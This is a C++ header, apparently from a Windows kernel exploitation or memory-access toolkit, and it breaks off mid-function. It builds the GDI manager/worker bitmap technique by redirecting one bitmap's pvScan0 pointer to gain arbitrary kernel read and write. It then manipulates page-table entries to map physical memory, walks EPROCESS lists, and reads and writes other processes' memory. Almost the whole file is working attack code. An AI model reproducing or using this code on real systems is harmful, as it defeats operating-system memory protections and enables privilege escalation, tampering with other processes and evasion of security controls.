#pragma once

#ifndef NOMINMAX
#define NOMINMAX
#endif

#include "WEC.hpp"

#include <Windows.h>
#include <array>
#include <atomic>
#include <cstdint>
#include <cstring>
#include <vector>

namespace wec::bitmap {

struct SurfaceLayout {
    uint32_t surfobj = 0x18;
    uint32_t pv_bits = 0x48;
    uint32_t pv_scan0 = 0x50;
    uint32_t flags = 0x70;
    uint32_t api_bitmap = 0x04000000;
};

namespace detail {

inline bool canonical_kernel(uint64_t value) noexcept {
    return (value >> 48) == 0xFFFFull;
}

inline uint32_t os_build() noexcept {
    using rtl_get_version_t = LONG(WINAPI*)(PRTL_OSVERSIONINFOW);
    auto fn = reinterpret_cast<rtl_get_version_t>(
        GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion"));
    RTL_OSVERSIONINFOW version{sizeof(version)};
    return fn && fn(&version) >= 0 ? version.dwBuildNumber : 0;
}

struct LocalImage {
    HMODULE module{};
    uint8_t* base{};
    IMAGE_NT_HEADERS64* nt{};

    explicit LocalImage(const wchar_t* name) noexcept {
        wchar_t path[MAX_PATH]{};
        const UINT chars = GetSystemDirectoryW(path, MAX_PATH);
        if (!chars || chars + 1 + wcslen(name) >= MAX_PATH) return;
        path[chars] = L'\\';
        wcscpy_s(path + chars + 1, MAX_PATH - chars - 1, name);
        module = LoadLibraryExW(path, nullptr, DONT_RESOLVE_DLL_REFERENCES);
        if (!module) return;
        base = reinterpret_cast<uint8_t*>(module);
        auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;
        nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE) nt = nullptr;
    }

    ~LocalImage() { if (module) FreeLibrary(module); }
    LocalImage(const LocalImage&) = delete;
    LocalImage& operator=(const LocalImage&) = delete;

    explicit operator bool() const noexcept { return module && base && nt; }
    uint64_t rva(const void* pointer) const noexcept {
        return static_cast<uint64_t>(
            static_cast<const uint8_t*>(pointer) - base);
    }
    bool contains(const uint8_t* pointer, size_t bytes = 1) const noexcept {
        return pointer >= base && bytes <= nt->OptionalHeader.SizeOfImage &&
            static_cast<size_t>(pointer - base) <=
                nt->OptionalHeader.SizeOfImage - bytes;
    }
};

inline bool read_wec(WEC& memory, uint64_t address, void* output,
                     size_t bytes, uint64_t dtb) noexcept {
    return memory.read_process_memory(address, output, bytes, dtb) == bytes;
}

inline uint64_t read64_wec(WEC& memory, uint64_t address,
                           uint64_t dtb) noexcept {
    uint64_t value = 0;
    read_wec(memory, address, &value, sizeof(value), dtb);
    return value;
}

inline uint64_t find_kernel_module(WEC& memory, const char* wanted) {
    const uint32_t rva = memory.kernel_ps_loaded_module_list_rva();
    if (!rva) return 0;
    const uint64_t head = memory.kernel_base() + rva;
    uint64_t link = read64_wec(memory, head, memory.system_dtb);
    for (unsigned guard = 0; guard < 512 && link && link != head; ++guard) {
        uint64_t image = read64_wec(memory, link + 0x30, memory.system_dtb);
        uint16_t name_bytes = 0;
        uint64_t name_buffer = 0;
        read_wec(memory, link + 0x58, &name_bytes, sizeof(name_bytes),
                 memory.system_dtb);
        name_buffer = read64_wec(memory, link + 0x60, memory.system_dtb);
        if (image && name_buffer && name_bytes && name_bytes < 512) {
            wchar_t wide[256]{};
            read_wec(memory, name_buffer, wide, name_bytes, memory.system_dtb);
            char narrow[256]{};
            WideCharToMultiByte(CP_ACP, 0, wide, -1, narrow,
                                static_cast<int>(sizeof(narrow)), nullptr,
                                nullptr);
            if (!_stricmp(narrow, wanted)) return image;
        }
        link = read64_wec(memory, link, memory.system_dtb);
    }
    return 0;
}

inline void add_unique(std::vector<uint64_t>& values, uint64_t value) {
    if (!value) return;
    for (uint64_t existing : values) if (existing == value) return;
    values.push_back(value);
}

inline bool has_indexed_load(const uint8_t* code, size_t bytes) noexcept {
    for (size_t i = 0; i + 4 <= bytes; ++i) {
        if (code[i] == 0x48 && code[i + 1] == 0x8B &&
            (code[i + 2] & 0xC7) == 0x04 &&
            (code[i + 3] & 0xC0) == 0xC0)
            return true;
    }
    return false;
}

inline void collect_session_slot_rvas(const LocalImage& image,
                                      const uint8_t* function,
                                      unsigned depth,
                                      std::vector<uint64_t>& direct_slots,
                                      std::vector<uint64_t>& slot_arrays) {
    if (!image.contains(function, 0x20) || depth > 2) return;
    constexpr size_t scan_bytes = 0x100;
    const size_t available = static_cast<size_t>(
        image.base + image.nt->OptionalHeader.SizeOfImage - function);
    const size_t count = available < scan_bytes ? available : scan_bytes;
    for (size_t i = 0; i + 7 <= count; ++i) {
        const uint8_t rex = function[i];
        if (rex >= 0x48 && rex <= 0x4F &&
            (function[i + 1] == 0x8D || function[i + 1] == 0x8B) &&
            (function[i + 2] & 0xC7) == 0x05) {
            int32_t displacement = 0;
            memcpy(&displacement, function + i + 3, sizeof(displacement));
            const uint8_t* target = function + i + 7 + displacement;
            const size_t tail = count - (i + 7);
            if (image.contains(target, 8) &&
                has_indexed_load(function + i + 7, tail < 20 ? tail : 20)) {
                const uint64_t target_rva = image.rva(target);
                if (function[i + 1] == 0x8D)
                    add_unique(direct_slots, target_rva);
                else
                    add_unique(slot_arrays, target_rva);
            }
        }
        if (function[i] == 0xE8 && i + 5 <= count) {
            int32_t displacement = 0;
            memcpy(&displacement, function + i + 1, sizeof(displacement));
            const uint8_t* target = function + i + 5 + displacement;
            if (image.contains(target, 8))
                collect_session_slot_rvas(image, target, depth + 1,
                                          direct_slots, slot_arrays);
        }
    }
}

inline std::vector<uint64_t> session_states(WEC& memory,
                                            const wchar_t* image_name,
                                            const char* export_name,
                                            const char* kernel_name,
                                            uint32_t session_id,
                                            bitmap_failure_info* diag) {
    std::vector<uint64_t> result;
    LocalImage image(image_name);
    const uint64_t kernel_base = find_kernel_module(memory, kernel_name);
    if (!image) {
        if (diag && !diag->detail) diag->detail = 1;
        return result;
    }
    if (!kernel_base) {
        if (diag && !diag->detail) diag->detail = 2;
        return result;
    }
    auto* entry = reinterpret_cast<uint8_t*>(
        GetProcAddress(image.module, export_name));
    if (!entry) {
        if (diag && !diag->detail) diag->detail = 3;
        return result;
    }

    std::vector<uint64_t> direct_slots, slot_arrays;
    collect_session_slot_rvas(image, entry, 0, direct_slots, slot_arrays);
    if (diag) {
        diag->direct_slots += static_cast<uint32_t>(direct_slots.size());
        diag->slot_arrays += static_cast<uint32_t>(slot_arrays.size());
        if (direct_slots.empty() && slot_arrays.empty() && !diag->detail)
            diag->detail = 4;
    }
    const uint64_t address_spaces[] = {memory.dtb, memory.system_dtb};
    for (unsigned address_space = 0; address_space < 2; ++address_space) {
        const uint64_t dtb = address_spaces[address_space];
        if (!dtb || (address_space == 1 && dtb == address_spaces[0]))
            continue;
        if (session_id == 0) {
            for (uint64_t rva : direct_slots) {
                const uint64_t state = read64_wec(
                    memory, kernel_base + rva, dtb);
                if (canonical_kernel(state)) add_unique(result, state);
            }
        } else {
            for (uint64_t rva : slot_arrays) {
                const uint64_t slots = read64_wec(
                    memory, kernel_base + rva, dtb);
                if (!canonical_kernel(slots)) continue;
                const uint64_t state = read64_wec(
                    memory,
                    slots + static_cast<uint64_t>(session_id - 1) * 8,
                    dtb);
                if (canonical_kernel(state)) add_unique(result, state);
            }
        }
    }
    if (diag) diag->states += static_cast<uint32_t>(result.size());
    return result;
}

inline std::vector<uint64_t> legacy_manager_globals(const LocalImage& image) {
    std::vector<uint64_t> result;
    if (!image) return result;
    const auto* section = IMAGE_FIRST_SECTION(image.nt);
    for (unsigned s = 0; s < image.nt->FileHeader.NumberOfSections; ++s) {
        if (!(section[s].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        const uint8_t* code = image.base + section[s].VirtualAddress;
        size_t size = section[s].Misc.VirtualSize;
        if (!image.contains(code, size)) continue;
        for (size_t i = 0; i + 0x120 <= size; ++i) {
            if (code[i] < 0x48 || code[i] > 0x4F || code[i + 1] != 0x8B ||
                (code[i + 2] & 0xC7) != 0x05)
                continue;
            bool has_808 = false, has_10000 = false, has_shift8 = false;
            for (size_t j = i + 7; j + 4 <= i + 0x120; ++j) {
                uint32_t value = 0;
                memcpy(&value, code + j, sizeof(value));
                has_808 |= value == 0x808;
                has_10000 |= value == 0x10000;
                has_shift8 |= code[j] == 0xC1 &&
                    (code[j + 2] == 8 || code[j + 3] == 8);
            }
            if (!has_808 || !has_10000 || !has_shift8) continue;
            int32_t displacement = 0;
            memcpy(&displacement, code + i + 3, sizeof(displacement));
            const uint8_t* target = code + i + 7 + displacement;
            if (image.contains(target, 8)) add_unique(result, image.rva(target));
        }
    }
    return result;
}

} // namespace detail

class Sentinel {
public:
    static constexpr size_t worker_bytes = 256;
    static constexpr uint32_t scratch_page_count = 128;

    Sentinel() = default;
    Sentinel(const Sentinel&) = delete;
    Sentinel& operator=(const Sentinel&) = delete;
    ~Sentinel() { destroy(); }

    void set_attempt(uint32_t attempt, uint32_t max_attempts) noexcept {
        diagnostics_.attempt = attempt;
        diagnostics_.max_attempts = max_attempts;
    }

    const bitmap_failure_info& diagnostics() const noexcept {
        return diagnostics_;
    }

    bool initialize(WEC& memory) {
        if (initialized_) return attached_wec_ == &memory;
        const uint32_t attempt = diagnostics_.attempt;
        const uint32_t max_attempts = diagnostics_.max_attempts;
        diagnostics_ = {};
        diagnostics_.attempt = attempt;
        diagnostics_.max_attempts = max_attempts;
        init_error_stage_ = 0;
        init_error_ = 0;
        surface_dtb_ = 0;
        manager_redirected_ = false;
        struct InitialMapping {
            WEC& memory;
            bool owned{};
            explicit InitialMapping(WEC& value) : memory(value) {
                if (memory.status == hyperspace_status::ready &&
                    !memory.hyperspace_depth) {
                    memory.enable_hyperspace();
                    owned = memory.status == hyperspace_status::mapped &&
                        memory.hyperspace_depth == 1;
                }
            }
            bool close() noexcept {
                if (!owned) return false;
                memory.disable_hyperspace();
                owned = false;
                return memory.status == hyperspace_status::ready &&
                    !memory.hyperspace_depth;
            }
            ~InitialMapping() { if (owned) memory.disable_hyperspace(); }
        } initial_mapping(memory);
        if (!initial_mapping.owned) return fail(1);
        diagnostics_.flags |= 0x0001;
        build_ = detail::os_build();
        diagnostics_.os_build = build_;
        h_manager_ = CreateBitmap(2, 1, 1, 32, nullptr);
        h_worker_ = CreateBitmap(64, 1, 1, 32, nullptr);
        if (!h_manager_ || !h_worker_) return fail(2, GetLastError());
        diagnostics_.flags |= 0x0002;

        if (!resolve_surfaces(memory)) return fail(3);
        diagnostics_.flags |= 0x0004;
        if (!surface_dtb_ ||
            !detail::read_wec(memory, manager_surface_ + layout_.pv_scan0,
                              &manager_original_scan0_, sizeof(uint64_t),
                              surface_dtb_))
            return fail(4);
        const uint64_t redirect = worker_surface_ + layout_.pv_scan0;
        if (memory.write_process_memory(manager_surface_ + layout_.pv_scan0,
                &redirect, sizeof(redirect), surface_dtb_) !=
                sizeof(redirect))
            return fail(5);
        manager_redirected_ = true;
        diagnostics_.flags |= 0x0008;
        uint64_t verify = 0;
        if (!detail::read_wec(memory, manager_surface_ + layout_.pv_scan0,
                              &verify, sizeof(verify), surface_dtb_) ||
            verify != redirect)
            return fail(6);
        initialized_ = true; // From here fail() must restore manager.pvScan0.
        kernel_base_ = memory.kernel_base();
        if (!resolve_pte_base(memory)) return fail(7);
        diagnostics_.flags |= 0x0010;
        if (!resolve_process_metadata(memory)) return fail(8);
        diagnostics_.flags |= 0x0020;
        if (!initial_mapping.close()) return fail(9);
        diagnostics_.flags |= 0x0040;
        if (!init_scratch_pool()) {
            diagnostics_.detail = scratch_error_stage_;
            return fail(10, scratch_error_ ? scratch_error_ : GetLastError());
        }
        diagnostics_.flags |= 0x0080;

        uint16_t mz = 0;
        if (!kread(kernel_base_, &mz, sizeof(mz)) || mz != 0x5A4D)
            return fail(11);
        diagnostics_.flags |= 0x0100;

        const uint64_t pde_base = pte_base_ +
            ((pte_base_ >> 9) & 0x7FFFFFFFF8ull);
        const uint64_t ppe_base = pte_base_ +
            ((pde_base >> 9) & 0x7FFFFFFFF8ull);
        const uint64_t pxe_base = pte_base_ +
            ((ppe_base >> 9) & 0x7FFFFFFFF8ull);
        pml4e_address_ = pxe_base + memory.pml4e_entry_index * 8;
        if (!detail::canonical_kernel(pml4e_address_)) return fail(12);
        diagnostics_.flags |= 0x0200;
        if (!memory.attach_hyperspace_pml4e_switch(
                this, &read_pml4e, &write_pml4e))
            return fail(13);
        diagnostics_.flags |= 0x0400;
        attached_wec_ = &memory;
        if (!memory.hyperspace_pml4e_absent()) return fail(14);
        diagnostics_.flags |= 0x0800;
        return true;
    }

    void destroy() noexcept {
        scratch_shutdown_.store(true, std::memory_order_release);
        while (scratch_gate_.test_and_set(std::memory_order_acquire))
            YieldProcessor();

        bool scratch_safe = restore_active_scratch();
        if (scratch_safe && scratch_pool_ && scratch_pte_cache_ &&
            scratch_ever_mapped_)
            scratch_safe = flush_scratch_translations();
        if (attached_wec_) {
            attached_wec_->destroy_hyperspace();
            attached_wec_ = nullptr;
        }
        if (scratch_pool_) {
            if (scratch_safe && scratch_awe_mapped_) {
                if (MapUserPhysicalPages(scratch_pool_, scratch_pfn_count_,
                                         nullptr))
                    scratch_awe_mapped_ = false;
                else
                    scratch_safe = false;
            }
            if (scratch_safe && !scratch_awe_mapped_ && scratch_pfns_ &&
                scratch_pfn_count_) {
                ULONG_PTR pages = scratch_pfn_count_;
                if (FreeUserPhysicalPages(GetCurrentProcess(), &pages,
                                          scratch_pfns_))
                    scratch_pfn_count_ = 0;
                else
                    scratch_safe = false;
            }
            if (scratch_safe && !scratch_awe_mapped_ && !scratch_pfn_count_)
                VirtualFree(scratch_pool_, 0, MEM_RELEASE);
            scratch_pool_ = nullptr;
        }
        if (scratch_pfns_) {
            VirtualFree(scratch_pfns_, 0, MEM_RELEASE);
            scratch_pfns_ = nullptr;
        }
        if (scratch_pte_cache_) {
            VirtualFree(scratch_pte_cache_, 0, MEM_RELEASE);
            scratch_pte_cache_ = nullptr;
        }
        if (manager_redirected_ && manager_surface_ && manager_original_scan0_) {
            if (!primitive_write(manager_surface_ + layout_.pv_scan0,
                    &manager_original_scan0_, sizeof(manager_original_scan0_)) &&
                !diagnostics_.detail)
                diagnostics_.detail = 10;
            manager_redirected_ = false;
        }
        if (h_manager_) { DeleteObject(h_manager_); h_manager_ = nullptr; }
        if (h_worker_) { DeleteObject(h_worker_); h_worker_ = nullptr; }
        initialized_ = false;
        translation_count_ = 0;
        translation_cursor_ = 0;
        translation_epoch_ = 1;
        scratch_use_clock_ = 0;
        for (auto& binding : scratch_bindings_) binding = {};
        scratch_active_ = false;
        scratch_ever_mapped_ = false;
        scratch_awe_mapped_ = false;
        scratch_pfn_count_ = 0;
        scratch_poisoned_ = !scratch_safe;
        scratch_gate_.clear(std::memory_order_release);
    }

    bool initialized() const noexcept { return initialized_; }
    uint32_t build() const noexcept { return build_; }
    uint32_t scratch_error() const noexcept { return scratch_error_; }
    uint32_t scratch_error_stage() const noexcept { return scratch_error_stage_; }
    uint32_t init_error() const noexcept { return init_error_; }
    uint32_t init_error_stage() const noexcept { return init_error_stage_; }

    void begin_translation_epoch() noexcept {
        if (++translation_epoch_ == 0) {
            translation_epoch_ = 1;
            for (auto& entry : translations_) entry.epoch = 0;
        }
    }

    uint64_t find_eprocess(uint32_t pid) const noexcept {
        if (!initialized_ || !system_eprocess_ || !pid_offset_) return 0;
        uint64_t process = system_eprocess_;
        for (unsigned guard = 0; guard < 4096; ++guard) {
            if (static_cast<uint32_t>(kread64(process + pid_offset_)) == pid)
                return process;
            const uint64_t link = kread64(process + process_links_offset_);
            if (!detail::canonical_kernel(link) ||
                link < process_links_offset_)
                return 0;
            process = link - process_links_offset_;
            if (process == system_eprocess_) break;
        }
        return 0;
    }

    uint64_t process_dtb(uint32_t pid) const noexcept {
        const uint64_t process = find_eprocess(pid);
        return process ? kread64(process + 0x28) &
            0x000FFFFFFFFFF000ull : 0;
    }

    uint64_t process_peb(uint32_t pid) const noexcept {
        const uint64_t process = find_eprocess(pid);
        return process ? kread64(process + peb_offset_) : 0;
    }

    std::vector<module_entry> enum_process_modules(uint32_t pid) noexcept {
        std::vector<module_entry> result;
        const uint64_t cr3 = process_dtb(pid);
        const uint64_t peb = process_peb(pid);
        if (!cr3 || !peb) return result;
        uint64_t ldr = 0;
        if (rpm(peb + 0x18, &ldr, sizeof(ldr), cr3) != sizeof(ldr) || !ldr)
            return result;
        const uint64_t head = ldr + 0x10;
        uint64_t link = 0;
        if (rpm(head, &link, sizeof(link), cr3) != sizeof(link)) return result;
        for (unsigned guard = 0; guard < 4096 && link && link != head; ++guard) {
            module_entry module{};
            rpm(link + 0x30, &module.base, sizeof(module.base), cr3);
            rpm(link + 0x40, &module.size, sizeof(module.size), cr3);
            uint16_t name_bytes = 0;
            uint64_t name_buffer = 0;
            rpm(link + 0x58, &name_bytes, sizeof(name_bytes), cr3);
            rpm(link + 0x60, &name_buffer, sizeof(name_buffer), cr3);
            if (name_buffer && name_bytes) {
                size_t chars = name_bytes / sizeof(wchar_t);
                if (chars > 255) chars = 255;
                rpm(name_buffer, module.name, chars * sizeof(wchar_t), cr3);
                module.name[chars] = L'\0';
            }
            if (module.base) result.push_back(module);
            if (rpm(link, &link, sizeof(link), cr3) != sizeof(link)) break;
        }
        return result;
    }

    bool kread(uint64_t address, void* output, size_t bytes) const noexcept {
        if (!initialized_ || !output || !bytes) return false;
        auto* out = static_cast<uint8_t*>(output);
        while (bytes) {
            const LONG part = static_cast<LONG>(
                bytes < worker_bytes ? bytes : worker_bytes);
            if (SetBitmapBits(h_manager_, sizeof(address), &address) !=
                    sizeof(address) ||
                GetBitmapBits(h_worker_, part, out) != part)
                return false;
            address += part;
            out += part;
            bytes -= part;
        }
        return true;
    }

    // Kernel stacks may be transitioned/outswapped while their ETHREAD still
    // carries a nonzero canonical InitialStack. Never pass such a VA to the
    // GDI primitive: walk with present-bit-only semantics and read through the
    // scratch physical mapping instead.
    bool kread_present(uint64_t address, void* output, size_t bytes,
                       uint64_t cr3) noexcept {
        if (!initialized_ || !output || !bytes || !cr3) return false;   
        auto* out = static_cast<uint8_t*>(output);
        while (bytes) {
            const size_t part = bytes < 0x1000 - (address & 0xFFF)
                ? bytes : 0x1000 - (address & 0xFFF);
            const uint64_t physical = translate_present(address, cr3);
            if (!physical || !read_physical(physical, out, part)) return false;
            address += part;
            out += part;
            bytes -= part;
        }
        return true;
    }

    bool kwrite(uint64_t address, const void* input, size_t bytes) const noexcept {
        if (!initialized_) return false;
        return primitive_write(address, input, bytes);
    }

    bool primitive_write(uint64_t address, const void* input,
                         size_t bytes) const noexcept {
        if (!input || !bytes || !h_manager_ || !h_worker_) return false;
        auto* in = static_cast<const uint8_t*>(input);
        while (bytes) {
            const LONG part = static_cast<LONG>(
                bytes < worker_bytes ? bytes : worker_bytes);
            if (SetBitmapBits(h_manager_, sizeof(address), &address) !=
                    sizeof(address) ||
                SetBitmapBits(h_worker_, part, in) != part)
                return false;
            address += part;
            in += part;
            bytes -= part;
        }
        return true;
    }

    bool primitive_read_current(void* output, size_t bytes) const noexcept {
        if (!output || !bytes || bytes > worker_bytes || !h_worker_)
            return false;
        return GetBitmapBits(h_worker_, static_cast<LONG>(bytes), output) ==
            static_cast<LONG>(bytes);
    }

    uint64_t kread64(uint64_t address) const noexcept {
        uint64_t value = 0;
        kread(address, &value, sizeof(value));
        return value;
    }

    bool read_physical(uint64_t physical, void* output,
                       size_t bytes) noexcept {
        if (!output || !bytes) return false;
        auto* out = static_cast<uint8_t*>(output);
        while (bytes) {
            const size_t part = bytes < 0x1000 - (physical & 0xFFF)
                ? bytes : 0x1000 - (physical & 0xFFF);
            uint64_t alias = 0;
            if (!map_scratch(physical, alias)) return false;
            memcpy(out, reinterpret_cast<const void*>(alias), part);
            if (!unmap_scratch()) return false;
            physical += part;
            out += part;
            bytes -= part;
        }
        return true;
    }

    bool write_physical(uint64_t physical, const void* input,
                        size_t bytes) noexcept {
        if (!input || !bytes) return false;
        auto* in = static_cast<const uint8_t*>(input);
        while (bytes) {
            const size_t part = bytes < 0x1000 - (physical & 0xFFF)
                ? bytes : 0x1000 - (physical & 0xFFF);
            uint64_t alias = 0;
            if (!map_scratch(physical, alias)) return false;
            memcpy(reinterpret_cast<void*>(alias), in, part);
            if (!unmap_scratch()) return false;
            physical += part;
            in += part;
            bytes -= part;
        }
        return true;
    }

    uint64_t translate(uint64_t address, uint64_t cr3) noexcept {
        cr3 &= 0x000FFFFFFFFFF000ull;
        const uint64_t page = address & ~0xFFFull;
        Translation* cached = nullptr;
        for (size_t i = 0; i < translation_count_; ++i) {
            if (!translations_[i].present_only &&
                translations_[i].cr3 == cr3 && translations_[i].page == page) {
                cached = &translations_[i];
                if (cached->epoch == translation_epoch_)
                    return cached->physical + (address & 0xFFF);
                break;
            }
        }
        const uint64_t physical = walk_translation(address, cr3);
        if (!physical) return 0;
        if (!cached) {
            if (translation_count_ < translations_.size())
                cached = &translations_[translation_count_++];
            else
                cached = &translations_[translation_cursor_++ %
                                        translations_.size()];
        }
        cached->cr3 = cr3;
        cached->page = page;
        cached->physical = physical & ~0xFFFull;
        cached->epoch = translation_epoch_;
        cached->present_only = false;
        return physical;
    }

private:
    struct Translation {
        uint64_t cr3{}, page{}, physical{}, epoch{};
        bool present_only{};
    };

    struct ScratchBinding {
        uint64_t target_pfn{};
        uint64_t last_use{};
    };

    uint64_t walk_translation(uint64_t address, uint64_t cr3,
                              bool allow_transition = true) noexcept {
        const auto usable = [allow_transition](uint64_t entry) noexcept {
            return (entry & 1) ||
                (allow_transition && (entry & (1ull << 11)));
        };
        uint64_t pml4e = 0;
        if (!read_physical(cr3 + ((address >> 39) & 0x1FF) * 8,
                           &pml4e, sizeof(pml4e)))
            return 0;
        if (!usable(pml4e)) return 0;

        uint64_t pdpte = 0;
        if (!read_physical((pml4e & 0x000FFFFFFFFFF000ull) +
                ((address >> 30) & 0x1FF) * 8, &pdpte, sizeof(pdpte)))
            return 0;
        if (!usable(pdpte)) return 0;
        if (pdpte & (1ull << 7))
            return (pdpte & 0x000FFFFFC0000000ull) +
                   (address & 0x3FFFFFFFull);

        uint64_t pde = 0;
        if (!read_physical((pdpte & 0x000FFFFFFFFFF000ull) +
                ((address >> 21) & 0x1FF) * 8, &pde, sizeof(pde)))
            return 0;
        if (!usable(pde)) return 0;
        if (pde & (1ull << 7))
            return (pde & 0x000FFFFFFFE00000ull) +
                   (address & 0x1FFFFFull);

        uint64_t pte = 0;
        if (!read_physical((pde & 0x000FFFFFFFFFF000ull) +
                ((address >> 12) & 0x1FF) * 8, &pte, sizeof(pte)))
            return 0;
        if (!usable(pte)) return 0;
        return (pte & 0x000FFFFFFFFFF000ull) + (address & 0xFFF);
    }

    uint64_t translate_present(uint64_t address, uint64_t cr3) noexcept {
        cr3 &= 0x000FFFFFFFFFF000ull;
        const uint64_t page = address & ~0xFFFull;
        Translation* cached = nullptr;
        for (size_t i = 0; i < translation_count_; ++i) {
            if (translations_[i].present_only &&
                translations_[i].cr3 == cr3 && translations_[i].page == page) {
                cached = &translations_[i];
                if (cached->epoch == translation_epoch_)
                    return cached->physical + (address & 0xFFF);
                break;
            }
        }
        const uint64_t physical = walk_translation(address, cr3, false);
        if (!physical) return 0;
        if (!cached) {
            if (translation_count_ < translations_.size())
                cached = &translations_[translation_count_++];
            else
                cached = &translations_[translation_cursor_++ %
                                        translations_.size()];
        }
        cached->cr3 = cr3;
        cached->page = page;
        cached->physical = physical & ~0xFFFull;
        cached->epoch = translation_epoch_;
        cached->present_only = true;
        return physical;
    }

public:
    size_t rpm(uint64_t address, void* output, size_t bytes,
               uint64_t cr3) noexcept {
        auto* out = static_cast<uint8_t*>(output);
        size_t total = 0;
        while (bytes) {
            const size_t part = bytes < 0x1000 - (address & 0xFFF)
                ? bytes : 0x1000 - (address & 0xFFF);
            const uint64_t physical = translate(address, cr3);
            if (!physical || !read_physical(physical, out, part)) break;
            address += part;
            out += part;
            bytes -= part;
            total += part;
        }
        return total;
    }

    size_t wpm(uint64_t address, const void* input, size_t bytes,
               uint64_t cr3) noexcept {
        auto* in = static_cast<const uint8_t*>(input);
        size_t total = 0;
        while (bytes) {
            const size_t part = bytes < 0x1000 - (address & 0xFFF)
                ? bytes : 0x1000 - (address & 0xFFF);
            const uint64_t physical = translate(address, cr3);
            if (!physical || !write_physical(physical, in, part)) break;
            address += part;
            in += part;
            bytes -= part;
            total += part;
        }
        return total;
    }

    bool compare_exchange_u64(uint64_t address, uint64_t expected,
                              uint64_t desired, uint64_t cr3,
                              uint64_t* observed = nullptr) noexcept {
        if ((address & 7) || (address & 0xFFF) > 0xFF8) return false;
        const uint64_t physical = translate(address, cr3);
        uint64_t alias = 0;
        if (!physical || !map_scratch(physical, alias)) return false;
        const uint64_t prior = static_cast<uint64_t>(
            _InterlockedCompareExchange64(
                reinterpret_cast<volatile long long*>(alias),
                static_cast<long long>(desired),
                static_cast<long long>(expected)));
        MemoryBarrier();
        const bool restored = unmap_scratch();
        if (observed) *observed = prior;
        return restored && prior == expected;
    }

    bool exchange_u64(uint64_t address, uint64_t desired, uint64_t cr3,
                      uint64_t* observed = nullptr) noexcept {
        if ((address & 7) || (address & 0xFFF) > 0xFF8) return false;
        const uint64_t physical = translate(address, cr3);
        uint64_t alias = 0;
        if (!physical || !map_scratch(physical, alias)) return false;
        const uint64_t prior = static_cast<uint64_t>(
            _InterlockedExchange64(
                reinterpret_cast<volatile long long*>(alias),
                static_cast<long long>(desired)));
        MemoryBarrier();
        const bool restored = unmap_scratch();
        if (observed) *observed = prior;
        return restored;
    }

    bool read_physical_u64(uint64_t physical, uint64_t* value) noexcept {
        return value && !(physical & 7) &&
            read_physical(physical, value, sizeof(*value));
    }

    bool compare_exchange_physical_u64(
        uint64_t physical, uint64_t expected, uint64_t desired,
        uint64_t* observed = nullptr) noexcept {
        if ((physical & 7) || (physical & 0xFFF) > 0xFF8) return false;
        uint64_t alias = 0;
        if (!map_scratch(physical, alias)) return false;
        const uint64_t prior = static_cast<uint64_t>(
            _InterlockedCompareExchange64(
                reinterpret_cast<volatile long long*>(alias),
                static_cast<long long>(desired),
                static_cast<long long>(expected)));
        MemoryBarrier();
        const bool restored = unmap_scratch();
        if (observed) *observed = prior;
        return restored && prior == expected;
    }

    bool exchange_physical_u64(uint64_t physical, uint64_t desired,
                               uint64_t* observed = nullptr) noexcept {
        if ((physical & 7) || (physical & 0xFFF) > 0xFF8) return false;
        uint64_t alias = 0;
        if (!map_scratch(physical, alias)) return false;
        const uint64_t prior = static_cast<uint64_t>(
            _InterlockedExchange64(
                reinterpret_cast<volatile long long*>(alias),
                static_cast<long long>(desired)));
        MemoryBarrier();
        const bool restored = unmap_scratch();
        if (observed) *observed = prior;
        return restored;
    }

private:
    HBITMAP h_manager_{};
    HBITMAP h_worker_{};
    uint64_t manager_surface_{};
    uint64_t worker_surface_{};
    uint64_t manager_original_scan0_{};
    uint64_t surface_dtb_{};
    uint64_t kernel_base_{};
    uint64_t pte_base_{};
    uint64_t pml4e_address_{};
    uint64_t system_eprocess_{};
    uint32_t pid_offset_{};
    uint32_t process_links_offset_{};
    uint32_t peb_offset_{};
    SurfaceLayout layout_{};
    uint32_t build_{};
    bool initialized_{};
    WEC* attached_wec_{};
    std::array<Translation, 512> translations_{};
    size_t translation_count_{};
    size_t translation_cursor_{};
    uint64_t translation_epoch_{1};
    void* scratch_pool_{};
    uint64_t scratch_pte_base_{};
    uint64_t* scratch_pte_cache_{};
    ULONG_PTR* scratch_pfns_{};
    ULONG_PTR scratch_pfn_count_{};
    std::array<ScratchBinding, scratch_page_count> scratch_bindings_{};
    uint64_t scratch_use_clock_{};
    uint32_t scratch_active_index_{};
    bool scratch_active_{};
    bool scratch_ever_mapped_{};
    bool scratch_awe_mapped_{};
    bool scratch_poisoned_{};
    std::atomic<bool> scratch_shutdown_{false};
    std::atomic_flag scratch_gate_ = ATOMIC_FLAG_INIT;
    bool manager_redirected_{};
    uint32_t scratch_error_{};
    uint32_t scratch_error_stage_{};
    uint32_t init_error_{};
    uint32_t init_error_stage_{};
    bitmap_failure_info diagnostics_{};

    static bool read_pml4e(void* context, uint64_t& value) noexcept {
        auto* self = static_cast<Sentinel*>(context);
        value = 0;
        return self && self->pml4e_address_ &&
            self->kread(self->pml4e_address_, &value, sizeof(value));
    }

    static bool write_pml4e(void* context, uint64_t value) noexcept {
        auto* self = static_cast<Sentinel*>(context);
        return self && self->pml4e_address_ &&
            self->kwrite(self->pml4e_address_, &value, sizeof(value));
    }

    bool refresh_scratch_pte_cache() noexcept {
        if (!scratch_pte_cache_ || !scratch_pte_base_ || !scratch_pfns_ ||
            scratch_pfn_count_ != scratch_page_count)
            return false;
        constexpr uint32_t batch = static_cast<uint32_t>(worker_bytes / 8);
        for (uint32_t i = 0; i < scratch_page_count; i += batch) {
            const uint32_t remaining = scratch_page_count - i;
            const uint32_t count = remaining < batch ? remaining : batch;
            if (!kread(scratch_pte_base_ + static_cast<uint64_t>(i) * 8,
                       scratch_pte_cache_ + i,
                       static_cast<size_t>(count) * sizeof(uint64_t)))
                return false;
        }
        for (uint32_t i = 0; i < scratch_page_count; ++i) {
            const uint64_t pte = scratch_pte_cache_[i];
            if ((pte & 0x7ull) != 0x7ull ||
                !(pte & 0x000FFFFFFFFFF000ull) ||
                ((pte & 0x000FFFFFFFFFF000ull) >> 12) != scratch_pfns_[i]) {
                scratch_error_stage_ = 15;
                scratch_error_ = i;
                return false;
            }
        }
        return true;
    }

    bool init_scratch_pool() noexcept {
        const SIZE_T bytes = static_cast<SIZE_T>(scratch_page_count) * 0x1000;
